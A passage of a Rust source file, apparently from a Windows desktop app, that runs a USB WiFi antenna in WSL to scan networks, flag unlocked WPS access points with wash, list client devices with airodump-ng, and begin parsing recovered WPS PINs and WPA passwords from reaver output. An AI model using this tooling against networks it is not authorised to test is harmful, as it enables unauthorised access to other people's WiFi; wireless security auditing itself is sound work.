//! Motor Linux headless (WSL2, distro `uifipill-wps`) para WiFi USB real:
//! escaneo de redes (`iw`), WPS (`wash`) y clientes (`airodump-ng`).
//!
//! La antena USB se pasa desde Windows con USB/IP (`usbipd` ya tiene el
//! dispositivo compartido; el attach lo hace el cliente `usbip` dentro de
//! WSL porque `usbipd attach` intenta cargar `vhci_hcd` como módulo y en
//! nuestro kernel va integrado). Config en `config/uifipill.json` (`linux`).

use serde::Serialize;
use std::io::{BufRead, BufReader};
use std::sync::{Arc, Mutex, OnceLock};
use std::process::{Stdio};
use std::thread;
use tauri::command;
use tauri::Emitter;

#[derive(Serialize)]
pub struct LinuxStatus {
    pub ready: bool,
    pub distro: String,
    pub kernel: String,
    pub interfaces: Vec<String>,
    pub message: String,
}

#[derive(Serialize, Clone, Default)]
pub struct LinuxNetwork {
    pub bssid: String,
    pub ssid: String,
    pub channel: u8,
    pub freq: u16,
    pub signal: i32,
    pub security: String,
    // WPS IE del beacon/probe (parseado de `iw scan`): el escaneo lo mide para
    // TODAS las redes, así la columna WPS no depende de una segunda pasada wash.
    #[serde(default)]
    pub wps_known: bool,
    #[serde(default)]
    pub wps_version: String,
    #[serde(default)]
    pub wps_locked: bool,
    #[serde(default)]
    pub wps_seen: bool,
    // Clients visibles en el BSS Load (station count) del beacon: cota inferior
    // sin MACs. `None` = el AP no publica BSS Load (→ «–»); `Some(0)` = BSS
    // Load real con 0 clientes (se muestra como 0 (BSS Load), distinto de «-»).
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub station_count: Option<i32>,
}

#[derive(Serialize, Clone)]
pub struct LinuxWpsEntry {
    pub bssid: String,
    pub essid: String,
    pub channel: u8,
    pub wps_version: String,
    pub wps_locked: bool,
    pub vendor: String,
}

#[derive(Serialize, Clone)]
pub struct LinuxClient {
    pub mac: String,
    pub bssid: String,
    pub frames: u32,
    pub signal: i32,
}

/// AP visto en las filas de BSS del CSV de airodump (no necesita cliente).
#[derive(Serialize, Clone, Default)]
pub struct LinuxAp {
    pub bssid: String,
    pub essid: String,
    pub channel: u8,
    pub freq: u16,
    pub signal: i32,
}

#[derive(Serialize, Default)]
pub struct LinuxResult {
    pub success: bool,
    pub message: String,
    pub networks: Vec<LinuxNetwork>,
    pub wps: Vec<LinuxWpsEntry>,
    pub clients: Vec<LinuxClient>,
    pub aps: Vec<LinuxAp>,
    pub output: String,
}

impl LinuxResult {
    fn fail(msg: String) -> Self {
        LinuxResult { success: false, message: msg, ..Default::default() }
    }
}

fn distro() -> String {
    crate::app_config::text("linux.distro", "uifipill-wps")
}

fn valid_busid(s: &str) -> bool {
    s.split('-').count() >= 2 && s.chars().all(|c| c.is_ascii_digit() || c == '-' || c == '.')
}

static LINUX_ANTENNA: Mutex<Option<String>> = Mutex::new(None);

/// BUSID de la antena WiFi USB en `usbipd list` (por defecto AIC 5/2.4 a69c:8d83; RT73 148f:2573 como alternativa 2.4).
fn antenna_busid_for(id: &str) -> Result<String, String> {
    let out = crate::process_util::hidden_command("usbipd")
        .arg("list")
        .output()
        .map_err(|e| format!("usbipd no disponible: {e}"))?;
    let text = String::from_utf8_lossy(&out.stdout);
    text.lines()
        .find(|l| l.contains(id))
        .and_then(|l| l.split_whitespace().next())
        .filter(|b| valid_busid(b))
        .map(|b| b.to_string())
        .ok_or_else(|| format!("antena {id} no presente en usbipd list"))
}

fn antenna_busid() -> Result<String, String> {
    let want = match LINUX_ANTENNA.lock() {
        Ok(g) => g.clone().unwrap_or_else(|| crate::app_config::text("linux.antennaId", "a69c:8d83")),
        Err(_) => crate::app_config::text("linux.antennaId", "a69c:8d83"),
    };
    antenna_busid_for(&want)
}

/// Selecciona la antena Linux para las siguientes operaciones (RT73 o AIC).
#[command]
pub fn linux_set_antenna(id: String) -> Result<String, String> {
    let id = id.trim().to_lowercase();
    if id != "148f:2573" && id != "a69c:8d83" {
        return Err(format!("antena no reconocida: {id}"));
    }
    if let Ok(mut guard) = LINUX_ANTENNA.lock() {
        *guard = Some(id.clone());
    }
    Ok(id)
}

static SCRIPT_SEQ: std::sync::atomic::AtomicU32 = std::sync::atomic::AtomicU32::new(0);

static APP_HANDLE: OnceLock<tauri::AppHandle> = OnceLock::new();

pub fn set_app_handle(h: tauri::AppHandle) {
    let _ = APP_HANDLE.set(h);
}

fn app_handle() -> Option<tauri::AppHandle> {
    APP_HANDLE.get().cloned()
}

fn emit_linux_line(app: Option<&tauri::AppHandle>, stream: &str, line: &str) {
    if let Some(a) = app {
        let _ = a.emit(
            "linux-output",
            serde_json::json!({ "stream": stream, "line": line }),
        );
    }
}

fn run_script(script: &str) -> Result<String, String> {
    // `wsl.exe ... sh -c` no siempre hereda el PATH de login y, con scripts
    // largos/citados, WSL puede manglearlos. Se escribe el script en un archivo
    // temporal y se ejecuta con `sh <ruta>`: preserva comillas y PATH.
    //
    // Streaming (2026-12-24): cada línea de stdout/stderr se emite por el evento
    // Tauri `linux-output` para que la consola muestre el feedback directo de
    // Linux mientras iw/wash/airodump/reaver corren. La salida completa sigue
    // llegando en `LinuxResult.output` para parsers y para el panel del motor.
    let full = format!(
        "export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin; {script}"
    );
    let seq = SCRIPT_SEQ.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
    let tmp = std::env::temp_dir().join(format!(
        "uifipill_linux_{}_{}.sh",
        std::process::id(),
        seq
    ));
    std::fs::write(&tmp, &full)
        .map_err(|e| format!("no se pudo escribir el script temporal: {e}"))?;
    let wsl_path = win_path_to_wsl(&tmp.to_string_lossy());
    let app = app_handle();
    let mut child = crate::process_util::hidden_command("wsl.exe")
        .args(["-d", &distro(), "--", "sh", &wsl_path])
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .map_err(|e| format!("no se pudo lanzar WSL: {e}"))?;
    let stdout = child
        .stdout
        .take()
        .ok_or_else(|| "WSL no devolvió stdout".to_string())?;
    let stderr = child
        .stderr
        .take()
        .ok_or_else(|| "WSL no devolvió stderr".to_string())?;

    let out_buf = Arc::new(Mutex::new(String::new()));
    let err_buf = Arc::new(Mutex::new(String::new()));

    let out_app = app.clone();
    let out_data = out_buf.clone();
    let h1 = thread::spawn(move || {
        let reader = BufReader::new(stdout);
        let mut text = String::new();
        for line in reader.lines() {
            let Ok(line) = line else { break };
            text.push_str(&line);
            text.push('\n');
            emit_linux_line(out_app.as_ref(), "stdout", &line);
        }
        *out_data
            .lock()
            .unwrap_or_else(|e| e.into_inner()) = text;
    });

    let err_app = app.clone();
    let err_data = err_buf.clone();
    let h2 = thread::spawn(move || {
        let reader = BufReader::new(stderr);
        let mut text = String::new();
        for line in reader.lines() {
            let Ok(line) = line else { break };
            text.push_str("[stderr] ");
            text.push_str(&line);
            text.push('\n');
            emit_linux_line(err_app.as_ref(), "stderr", &line);
        }
        *err_data
            .lock()
            .unwrap_or_else(|e| e.into_inner()) = text;
    });

    let _ = child.wait();
    let _ = h1.join();
    let _ = h2.join();
    let _ = std::fs::remove_file(&tmp);

    let mut text = out_buf
        .lock()
        .unwrap_or_else(|e| e.into_inner())
        .clone();
    let err = err_buf
        .lock()
        .unwrap_or_else(|e| e.into_inner())
        .clone();
    if !err.trim().is_empty() {
        if !text.ends_with('\n') {
            text.push('\n');
        }
        text.push_str(&err);
    }
    Ok(text)
}

/// No se libera la antena al terminar: el `usbip detach` de esta build solo
/// acepta puerto (`-p`) y no busid, y `-p 0` es ambiguo con dos antenas
/// (podía soltar el AIC). Se dejan adjuntas en WSL para reutilizar; para
/// Windows se libera desde la acción/CLI de USB/IP, no aquí.
fn detach_script(_busid: &str) -> String {
    String::new()
}

/// Prefijo: adjunta la antena a WSL (idempotente) y resuelve `$iface`.
/// AIC (3-2): si la interfaz aic8800 ya existe, la reutiliza; si no, carga los
/// módulos **antes** de attach y reintenta. No hace el ciclo destructivo
/// detach-all/attach que dejaba el AIC sin probe (errno -110). RT73 reutiliza
/// su interfaz por driver. Ninguna se libera al terminar: el `usbip detach` de
/// esta build solo acepta puerto (`-p`) y `-p 0` es ambiguo con dos antenas
/// (podía soltar el AIC). Se quedan adjuntas en WSL para reutilizar; para
/// Windows se liberan por CLI/acción, no aquí.
fn attach_and_iface(busid: &str) -> String {
    let detach = detach_script(busid);
    format!(
        "trap '{detach}' EXIT; \
         iface=''; \
         for i in 1 2 3; do \
           if [ '{busid}' = '3-2' ]; then \
             for c in $(iw dev 2>/dev/null | awk '/Interface/ {{print $2}}'); do \
u=$(cat \"/sys/class/net/$c/device/uevent\" 2>/dev/null); \
              d=$(readlink -f \"/sys/class/net/$c/device/driver\" 2>/dev/null); \
              case \"$u $d\" in *a69c*|*aic8800*) iface=\"$c\"; break 2;; esac; \
             done; \
           else \
             for c in $(iw dev 2>/dev/null | awk '/Interface/ {{print $2}}'); do \
               d=$(readlink -f \"/sys/class/net/$c/device/driver\" 2>/dev/null); \
               case \"$d\" in *rt73*) iface=\"$c\"; break 2;; esac; \
             done; \
           fi; \
           [ -n \"$iface\" ] && break; \
           sleep 1; \
         done; \
         if [ -z \"$iface\" ]; then \
           if [ '{busid}' = '3-2' ]; then \
              [ -e /lib/firmware/fmacfw.bin ] || ln -sf /lib/firmware/aic/aic8800D80/fmacfw_8800d80_u02.bin /lib/firmware/fmacfw.bin; \
              [ -e /lib/firmware/fw_patch.bin ] || ln -sf /lib/firmware/aic/aic8800D80/fw_patch_8800d80_u02.bin /lib/firmware/fw_patch.bin; \
              [ -e /lib/firmware/fw_adid.bin ] || ln -sf /lib/firmware/aic/aic8800D80/fw_adid_8800d80_u02.bin /lib/firmware/fw_adid.bin; \
              [ -e /lib/firmware/fw_patch_table.bin ] || ln -sf /lib/firmware/aic/aic8800D80/fw_patch_table_8800d80_u02.bin /lib/firmware/fw_patch_table.bin; \
              [ -e /lib/firmware/aic_userconfig.txt ] || ln -sf /lib/firmware/aic/aic8800D80/aic_userconfig.txt /lib/firmware/aic_userconfig.txt; \
              [ -e /lib/firmware/aic_userconfig_8800d80.txt ] || ln -sf /lib/firmware/aic/aic8800D80/aic_userconfig_8800d80.txt /lib/firmware/aic_userconfig_8800d80.txt; \
           fi; \
           hostip=$(ip route | awk '/^default/ {{print $3; exit}}'); \
           echo \"HOST=$hostip\"; \
           attached=0; \
           for a in 1 2 3 4 5 6 7 8 9 10; do \
             if usbip attach -r \"$hostip\" -b {busid} 2>/dev/null; then attached=1; break; fi; \
             sleep 1; \
           done; \
           [ \"$attached\" = 1 ] || true; \
            sleep 2; \
           if [ '{busid}' = '3-2' ]; then \
              [ -e /lib/firmware/fmacfw.bin ] || ln -sf /lib/firmware/aic/aic8800D80/fmacfw_8800d80_u02.bin /lib/firmware/fmacfw.bin; \
              [ -e /lib/firmware/fw_patch.bin ] || ln -sf /lib/firmware/aic/aic8800D80/fw_patch_8800d80_u02.bin /lib/firmware/fw_patch.bin; \
              [ -e /lib/firmware/fw_adid.bin ] || ln -sf /lib/firmware/aic/aic8800D80/fw_adid_8800d80_u02.bin /lib/firmware/fw_adid.bin; \
              [ -e /lib/firmware/fw_patch_table.bin ] || ln -sf /lib/firmware/aic/aic8800D80/fw_patch_table_8800d80_u02.bin /lib/firmware/fw_patch_table.bin; \
              [ -e /lib/firmware/aic_userconfig.txt ] || ln -sf /lib/firmware/aic/aic8800D80/aic_userconfig.txt /lib/firmware/aic_userconfig.txt; \
              [ -e /lib/firmware/aic_userconfig_8800d80.txt ] || ln -sf /lib/firmware/aic/aic8800D80/aic_userconfig_8800d80.txt /lib/firmware/aic_userconfig_8800d80.txt; \
              modprobe aic_load_fw 2>/dev/null || true; \
              modprobe aic8800_fdrv 2>/dev/null || true; \
              sleep 3; \
           fi; \
           for i in 1 2 3 4 5 6 7 8 9 10; do \
             if [ '{busid}' = '3-2' ]; then \
               for c in $(iw dev 2>/dev/null | awk '/Interface/ {{print $2}}'); do \
                 d=$(readlink -f \"/sys/class/net/$c/device/driver\" 2>/dev/null); \
                 u=$(cat \"/sys/class/net/$c/device/uevent\" 2>/dev/null); \
                  d=$(readlink -f \"/sys/class/net/$c/device/driver\" 2>/dev/null); \
                  case \"$u $d\" in *a69c*|*aic8800*) iface=\"$c\"; break 2;; esac; \
               done; \
             else \
               iface=$(iw dev 2>/dev/null | awk '/Interface/ {{print $2; exit}}'); \
             fi; \
             [ -n \"$iface\" ] && break; \
             sleep 1; \
           done; \
         fi; \
         sleep 2; \
         if [ -z \"$iface\" ]; then echo SIN_ANTENA; if [ '{busid}' = '3-2' ]; then dmesg | grep -iE \"MM_SET_STACK|-110|aicwf_usb_probe|probe of\" | tail -6; fi; exit 2; fi; \\
         echo \"LINUX_IFACE=$iface DRIVER=$(basename \"$(readlink -f \"/sys/class/net/$iface/device/driver\" 2>/dev/null)\")\"; \
         if [ '{busid}' = '3-2' ]; then \
           for i in 1 2 3; do ip link set \"$iface\" up 2>/dev/null && break; sleep 1; done; \
         fi; "
    )
}


const SET_MONITOR: &str = "ip link set \"$iface\" down 2>/dev/null; for i in 1 2 3; do iw dev \"$iface\" set type monitor && break; sleep 1; done; ip link set \"$iface\" up; ";
const SET_MONITOR_MAC: &str = "ip link set \"$iface\" down 2>/dev/null; ip link set \"$iface\" address \"$(cat /sys/class/net/$iface/address 2>/dev/null)\" 2>/dev/null; iw dev \"$iface\" set type monitor 2>/dev/null; ip link set \"$iface\" up 2>/dev/null; ";
const SET_MANAGED: &str = "ip link set \"$iface\" down 2>/dev/null; iw dev \"$iface\" set type managed 2>/dev/null; ip link set \"$iface\" up; ";

#[tauri::command]
pub fn export_console_log(lines: Vec<String>) -> Result<String, String> {
    let dir = std::env::var("USERPROFILE")
        .map(|p| format!("{p}\\Documents\\UIFIPILL_logs"))
        .unwrap_or_else(|_| std::env::temp_dir().to_string_lossy().to_string());
    std::fs::create_dir_all(&dir)
        .map_err(|e| format!("no se pudo crear {dir}: {e}"))?;
    let ts = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_secs())
        .unwrap_or(0);
    let path = format!("{dir}\\uifipill_logs_{ts}.txt");
    let mut content = String::from("UIFIPILL - export de consola\n");
    content.push_str(&format!("Lineas: {}\n\n", lines.len()));
    content.push_str(&lines.join("\n"));
    if !lines.is_empty() && !lines.last().map(|l| l.ends_with('\n')).unwrap_or(false) {
        content.push('\n');
    }
    std::fs::write(&path, content).map_err(|e| format!("no se pudo escribir {path}: {e}"))?;
    Ok(path)
}

fn first_lines(text: &str, n: usize) -> String {
    text.lines().take(n).collect::<Vec<_>>().join(" | ")
}

fn sin_antena_message(out: &str) -> String {
    let aic_hint = if out.contains("-110") || out.contains("MM_SET_STACK") {
        " Detectado fallo de probe AIC (-110): prueba el botón 'Recuperar AIC (soft, admin)' (experimental, UAC); si no basta, power-cycle/replug (única recuperación confirmada)."
    } else {
        " Si es AIC, desconecta/reconecta la antena (power-cycle) y reintenta: el detach/attach por software no siempre la recupera."
    };
    format!(
        "Antena no visible en Linux (USB/IP sin adjuntar).{} Salida: {}",
        aic_hint,
        first_lines(out, 30)
    )
}

fn freq_to_channel(freq: u16) -> u8 {
    match freq {
        2412..=2472 => (((freq as u32) - 2407) / 5) as u8,
        2484 => 14,
        5000..=5895 => (((freq as u32) - 5000) / 5) as u8,
        _ => 0,
    }
}

fn parse_iw_scan(text: &str) -> Vec<LinuxNetwork> {
    #[derive(Default)]
    struct Cur {
        net: LinuxNetwork,
        rsn: bool,
        wpa: bool,
        privacy: bool,
        wps_known: bool,
        wps_version: String,
        wps_locked: bool,
        wps_active: bool,
        station_count: Option<i32>,
    }
    fn flush(cur: &mut Option<Cur>, out: &mut Vec<LinuxNetwork>) {
        if let Some(c) = cur.take() {
            let mut net = c.net;
            net.security = if c.rsn {
                "WPA2".into()
            } else if c.wpa {
                "WPA".into()
            } else if c.privacy {
                "WEP".into()
            } else {
                "Abierta".into()
            };
            net.wps_known = c.wps_known;
            net.wps_version = c.wps_version;
            net.wps_locked = c.wps_locked;
            // iw sólo imprime el bloque WPS si el IE está presente: ausencia = no
            // anuncia WPS (medido), no «sin medir».
            net.wps_seen = !c.wps_known;
            net.station_count = c.station_count;
            out.push(net);
        }
    }
    let mut out = Vec::new();
    let mut cur: Option<Cur> = None;
    for line in text.lines() {
        let t = line.trim();
        if let Some(rest) = t.strip_prefix("BSS ") {
            flush(&mut cur, &mut out);
            let mac = rest.split('(').next().unwrap_or("").trim().to_lowercase();
            if mac.len() == 17 && mac.contains(':') {
                cur = Some(Cur { net: LinuxNetwork { bssid: mac, ..Default::default() }, ..Default::default() });
            }
            continue;
        }
        let Some(c) = cur.as_mut() else { continue };
        // BSS Load: "* station count: N" (cota inferior de clientes del beacon).
        if let Some(v) = t.strip_prefix("* station count:") {
            c.station_count = v.trim().parse::<i32>().ok();
            continue;
        }
        // Bloque WPS de iw: el encabezado lleva la versión y las líneas
        // " * ..." dentro del bloque hasta la siguiente IE. Sin bloque = no IE WPS.
        if t.starts_with("WPS:") {
            c.wps_active = true;
            if let Some(v) = t.split("Version:").nth(1) {
                c.wps_version = v.split_whitespace().next().unwrap_or("").to_string();
            }
            continue;
        }
        if c.wps_active {
            if t.is_empty() {
                continue;
            }
            if t.starts_with('*') {
                if let Some(v) = t.strip_prefix("* Version:") {
                    c.wps_version = v.split_whitespace().next().unwrap_or("").to_string();
                } else if t.contains("Wi-Fi Protected Setup State:") {
                    c.wps_known = true;
                } else if t.contains("AP setup locked: 0x01") {
                    c.wps_locked = true;
                }
                continue;
            }
            c.wps_active = false;
        }
        if let Some(v) = t.strip_prefix("freq:") {
            // iw puede imprimir "freq: 2412.0" (float): el canal actual lo
            // perdía y las redes quedaban CH0.
            c.net.freq = v.trim().parse::<f32>().unwrap_or(0.0) as u16;
            c.net.channel = freq_to_channel(c.net.freq);
        } else if let Some(v) = t.strip_prefix("signal:") {
            c.net.signal = v
                .split_whitespace()
                .next()
                .and_then(|x| x.parse::<f32>().ok())
                .map(|x| x as i32)
                .unwrap_or(0);
        } else if let Some(v) = t.strip_prefix("SSID:") {
            c.net.ssid = v.trim().to_string();
        } else if t.starts_with("capability:") {
            c.privacy = t.contains("Privacy");
        } else if t.starts_with("RSN:") {
            c.rsn = true;
        } else if t.starts_with("WPA:") {
            c.wpa = true;
        }
    }
    flush(&mut cur, &mut out);
    out
}

fn parse_wash(text: &str) -> Vec<LinuxWpsEntry> {
    let mut out = Vec::new();
    for line in text.lines() {
        let t = line.trim();
        if t.is_empty() || t.starts_with("BSSID") || t.starts_with("---") {
            continue;
        }
        let p: Vec<&str> = t.split_whitespace().collect();
        if p.len() < 5 || p[0].len() != 17 || !p[0].contains(':') {
            continue;
        }
        let (vendor, essid) = if p.len() >= 7 {
            (p[5].to_string(), p[6..].join(" "))
        } else {
            (String::new(), p[5..].join(" "))
        };
        out.push(LinuxWpsEntry {
            bssid: p[0].to_lowercase(),
            essid,
            channel: p[1].parse().unwrap_or(0),
            wps_version: p[3].to_string(),
            wps_locked: p[4].eq_ignore_ascii_case("yes"),
            vendor,
        });
    }
    out
}

fn parse_airodump_csv(text: &str) -> Vec<LinuxClient> {
    let mut out = Vec::new();
    let mut in_sta = false;
    for line in text.lines() {
        let t = line.trim();
        if t.starts_with("Station MAC") {
            in_sta = true;
            continue;
        }
        if !in_sta {
            continue;
        }
        let p: Vec<&str> = t.split(',').map(|s| s.trim()).collect();
        if p.len() < 6 || p[0].len() != 17 {
            continue;
        }
        out.push(LinuxClient {
            mac: p[0].to_lowercase(),
            bssid: p[5].to_lowercase(),
            frames: p[4].parse().unwrap_or(0),
            signal: p[3].parse().unwrap_or(0),
        });
    }
    out
}

/// APs de las filas BSS del CSV (antes de la secuencia "Station MAC"). El
/// cliente necesita esto para pintar APs que el escaneo iw no vio pero sí
/// airodump (44:3B..., B4:B0..., CC:ED... en los logs).
fn parse_airodump_aps(text: &str) -> Vec<LinuxAp> {
    let mut out = Vec::new();
    let mut in_sta = false;
    for line in text.lines() {
        let t = line.trim();
        if t.starts_with("Station MAC") {
            in_sta = true;
            continue;
        }
        if in_sta {
            continue;
        }
        let p: Vec<&str> = t.split(',').map(|s| s.trim()).collect();
        if p.len() < 14 || p[0].len() != 17 {
            continue;
        }
        let bssid = p[0].to_uppercase();
        if bssid == "00:00:00:00:00:00" {
            continue;
        }
        let channel = p[3].parse::<i32>().unwrap_or(0);
        if channel <= 0 {
            continue;
        }
        let essid = p.get(13).unwrap_or(&"").trim().to_string();
        out.push(LinuxAp {
            bssid,
            essid,
            channel: channel as u8,
            freq: 0,
            signal: 0,
        });
    }
    out
}

#[command]
pub fn linux_engine_status() -> LinuxStatus {
    let d = distro();
    let busid = match antenna_busid() {
        Ok(b) => b,
        Err(e) => return LinuxStatus { ready: false, distro: d, kernel: String::new(), interfaces: vec![], message: format!("❌ {e}") },
    };
    // Una sola invocación: adjunta, lee kernel/interfaces y deja la antena
    // adjunta en WSL (reutilizable; no se libera por `-p 0` ambiguo). Antes se
    // adjuntaba en una wsl.exe y se consultaba en otra; la antena quedaba
    // "busy" y la segunda vista no la veía.
    let script = format!(
        "{}uname -r; iw dev 2>/dev/null | awk '/Interface/ {{print \"IF:\" $2}}'; {}",
        attach_and_iface(&busid),
        detach_script(&busid)
    );
    match run_script(&script) {
        Ok(out) => {
            let kernel = out
                .lines()
                .find(|l| l.contains("microsoft") || (l.contains('-') && !l.starts_with("IF:") && !l.starts_with("HOST=") && !l.contains("SIN_ANTENA")))
                .unwrap_or("")
                .trim()
                .to_string();
            let interfaces: Vec<String> = out
                .lines()
                .filter_map(|l| l.strip_prefix("IF:"))
                .map(|s| s.trim().to_string())
                .collect();
            let ready = !kernel.is_empty() && !out.contains("SIN_ANTENA");
            let antena = if interfaces.is_empty() {
                "antena no visible tras adjuntar".to_string()
            } else {
                "antena adjunta en WSL (reutilizada; no se libera)".to_string()
            };
            let message = if ready {
                format!(
                    "Motor Linux listo: {} · kernel {} · {} · interfaces: {}",
                    d,
                    kernel,
                    antena,
                    if interfaces.is_empty() { "ninguna".to_string() } else { interfaces.join(", ") }
                )
            } else {
                format!("Motor Linux no disponible: {}", first_lines(&out, 4))
            };
            LinuxStatus { ready, distro: d, kernel, interfaces, message }
        }
        Err(e) => LinuxStatus { ready: false, distro: d, kernel: String::new(), interfaces: vec![], message: e },
    }
}

fn iw_scan_result(out: &str, label: &str) -> LinuxResult {
    if out.contains("SIN_ANTENA") {
        return LinuxResult::fail(sin_antena_message(out));
    }
    let networks = parse_iw_scan(out);
    if networks.is_empty() {
        return LinuxResult {
            success: false,
            message: format!("Linux (iw {label}): sin redes. Salida: {}", first_lines(out, 6)),
            output: out.to_string(),
            ..Default::default()
        };
    }
    LinuxResult {
        success: true,
        message: format!("Linux (iw {label}): {} red(es) escaneadas.", networks.len()),
        networks,
        output: out.to_string(),
        ..Default::default()
    }
}

fn iw_scan_with_mode(busid: &str, mode: &str, label: &str) -> LinuxResult {
    let script = format!("{}{}iw dev \"$iface\" scan 2>&1; {}", attach_and_iface(busid), mode, detach_script(busid));
    match run_script(&script) {
        Ok(out) => iw_scan_result(&out, label),
        Err(e) => LinuxResult::fail(e),
    }
}

fn scan_with_antenna(busid: &str) -> LinuxResult {
    // Monitor primero (ruta histórica, necesaria para AIC 5 GHz). Si no devuelve
    // redes se reintenta en gestionado: RT73 por USB/IP devuelve 0 en monitor y
    // redes en gestionado (medido), así que sin este fallback la tabla quedaba
    // vacía cuando el AIC estaba degradado.
    let mon = iw_scan_with_mode(busid, SET_MONITOR, "monitor");
    if mon.success {
        return mon;
    }
    iw_scan_with_mode(busid, SET_MANAGED, "gestionado")
}

fn scan_networks_blocking() -> LinuxResult {
    let aic = crate::app_config::text("linux.antennaId", "a69c:8d83");
    let rt73 = "148f:2573";
    let ids: Vec<String> = if aic.eq_ignore_ascii_case(rt73) {
        vec![aic]
    } else {
        vec![aic, rt73.to_string()]
    };
    let mut last = LinuxResult::fail("Sin antenas para escanear".to_string());
    for id in ids {
        let busid = match antenna_busid_for(&id) {
            Ok(b) => b,
            Err(e) => {
                last = LinuxResult::fail(e);
                continue;
            }
        };
        let r = scan_with_antenna(&busid);
        if r.success && !r.networks.is_empty() {
            return r;
        }
        last = r;
    }
    last
}

#[command]
pub async fn linux_scan_networks() -> LinuxResult {
    tauri::async_runtime::spawn_blocking(scan_networks_blocking)
        .await
        .unwrap_or_else(|_| LinuxResult::fail("join error".into()))
}

fn wps_scan_blocking(seconds: u64) -> LinuxResult {
    let secs = seconds.clamp(5, 120);
    let busid = match antenna_busid() {
        Ok(b) => b,
        Err(e) => return LinuxResult::fail(format!("❌ {e}")),
    };
    // El `-5` de wash se elige por el driver de la interfaz (AIC), no por el
    // busid fijo: así funciona aunque el busid del AIC cambie de puerto.
    let script = format!(
        "{}{}WASH_ARG=\"\"; drv=$(readlink -f \"/sys/class/net/$iface/device/driver\" 2>/dev/null); case \"$drv\" in *aic8800*) WASH_ARG=\"-5\";; esac; timeout {secs} wash -i \"$iface\" $WASH_ARG 2>&1; {}",
        attach_and_iface(&busid),
        SET_MONITOR,
        detach_script(&busid)
    );
    match run_script(&script) {
        Ok(out) => {
            if out.contains("SIN_ANTENA") {
                return LinuxResult::fail(sin_antena_message(&out));
            }
            if out.contains("pcap_activate status -5") || out.contains("No such device exists") {
                let iface = out
                    .lines()
                    .find(|l| l.contains("LINUX_IFACE="))
                    .unwrap_or("(sin LINUX_IFACE)");
                return LinuxResult::fail(format!(
                    "❌ La antena no expone interfaz para pcap (pcap_activate -5). {iface} \
                     Revisa «Estado motor Linux» y vuelve a adjuntar; si persiste, el driver/firmware \
                     no creó la interfaz en modo monitor. Salida: {}",
                    first_lines(&out, 12)
                ));
            }
            let wps = parse_wash(&out);
            if wps.is_empty() {
                return LinuxResult {
                    success: false,
                    message: format!("Linux (wash): sin APs WPS en {secs}s. Salida: {}", first_lines(&out, 4)),
                    output: out,
                    ..Default::default()
                };
            }
            let open = wps.iter().filter(|w| !w.wps_locked).count();
            LinuxResult {
                success: true,
                message: format!("Linux (wash): {} AP(s) con WPS ({open} abierta(s)).", wps.len()),
                wps,
                output: out,
                ..Default::default()
            }
        }
        Err(e) => LinuxResult::fail(e),
    }
}

#[command]
pub async fn linux_wps_scan(seconds: Option<u64>) -> LinuxResult {
    let secs = seconds.unwrap_or(20);
    tauri::async_runtime::spawn_blocking(move || wps_scan_blocking(secs))
        .await
        .unwrap_or_else(|_| LinuxResult::fail("join error".into()))
}

fn clients_scan_blocking(channel: u8, seconds: u64) -> LinuxResult {
    let secs = seconds.clamp(5, 120);
    let busid = match antenna_busid() {
        Ok(b) => b,
        Err(e) => return LinuxResult::fail(format!("❌ {e}")),
    };
    let ch_arg = if channel == 0 { String::new() } else { format!("-c {channel} ") };
    let script = format!(
        "{}{}rm -f /tmp/uifipill_cli-* /tmp/uifipill_cli.err /tmp/uifipill_cli.stdout; timeout {secs} airodump-ng {ch_arg}-i \"$iface\" --output-format csv -w /tmp/uifipill_cli >/dev/null 2>/tmp/uifipill_cli.err; echo \"EXIT=$?\"; sleep 2; echo '--- CSV ---'; cat /tmp/uifipill_cli-01.csv 2>/dev/null; echo '--- AIRODUMP ERR ---'; head -30 /tmp/uifipill_cli.err 2>/dev/null; {}",
        attach_and_iface(&busid),
        SET_MONITOR,
        detach_script(&busid)
    );
    match run_script(&script) {
        Ok(out) => {
            if out.contains("SIN_ANTENA") {
                return LinuxResult::fail(sin_antena_message(&out));
            }
            if out.contains("pcap_activate status -5") || out.contains("No such device exists") {
                let iface = out
                    .lines()
                    .find(|l| l.contains("LINUX_IFACE="))
                    .unwrap_or("(sin LINUX_IFACE)");
                return LinuxResult::fail(format!(
                    "❌ La antena no expone interfaz para pcap (pcap_activate -5). {iface} \
                     Revisa «Estado motor Linux» y vuelve a adjuntar; si persiste, el driver/firmware \
                     no creó la interfaz en modo monitor. Salida: {}",
                    first_lines(&out, 12)
                ));
            }
            let clients = parse_airodump_csv(&out);
            let aps = parse_airodump_aps(&out);
            if clients.is_empty() {
                return LinuxResult {
                    success: false,
                    message: format!(
                        "Linux (airodump): sin clientes en {secs}s (canal {}). Salida: {}",
                        if channel == 0 { "auto".to_string() } else { channel.to_string() },
                        first_lines(&out, 15)
                    ),
                    aps,
                    output: out,
                    ..Default::default()
                };
            }
            let mut macs: Vec<String> = clients.iter().map(|c| c.mac.clone()).collect();
            macs.sort();
            macs.dedup();
            LinuxResult {
                success: true,
                message: format!("Linux (airodump): {} cliente(s) únicos en {secs}s.", macs.len()),
                clients,
                aps,
                output: out,
                ..Default::default()
            }
        }
        Err(e) => LinuxResult::fail(e),
    }
}

#[command]
pub async fn linux_clients_scan(channel: u8, seconds: Option<u64>) -> LinuxResult {
    let secs = seconds.unwrap_or(20);
    tauri::async_runtime::spawn_blocking(move || clients_scan_blocking(channel, secs))
        .await
        .unwrap_or_else(|_| LinuxResult::fail("join error".into()))
}

#[derive(Serialize, Default)]
pub struct LinuxReaverResult {
    pub success: bool,
    pub pin: Option<String>,
    pub psk: Option<String>,
    pub message: String,
    pub output: String,
}

fn valid_mac(s: &str) -> bool {
    let parts: Vec<&str> = s.split(':').collect();
    parts.len() == 6 && parts.iter().all(|p| p.len() == 2 && p.chars().all(|c| c.is_ascii_hexdigit()))
}

/// Extrae PIN/PSK de la salida de reaver (líneas `WPS PIN: '...'` / `WPA PSK: '...'`).
fn parse_reaver_output(text: &str) -> (Option<String>, Option<String>) {
    let mut pin = None;
    let mut psk = None;
    for line in text.lines() {
        let t = line.trim();
        if let Some(v) = t.split("WPS PIN:").nth(1) {
            let v = v.trim().trim_matches('\'').split_whitespace().next().unwrap_or("").trim_matches('\'');
            if v.len() >= 7 && v.chars().all(|c| c.is_ascii_digit()) {
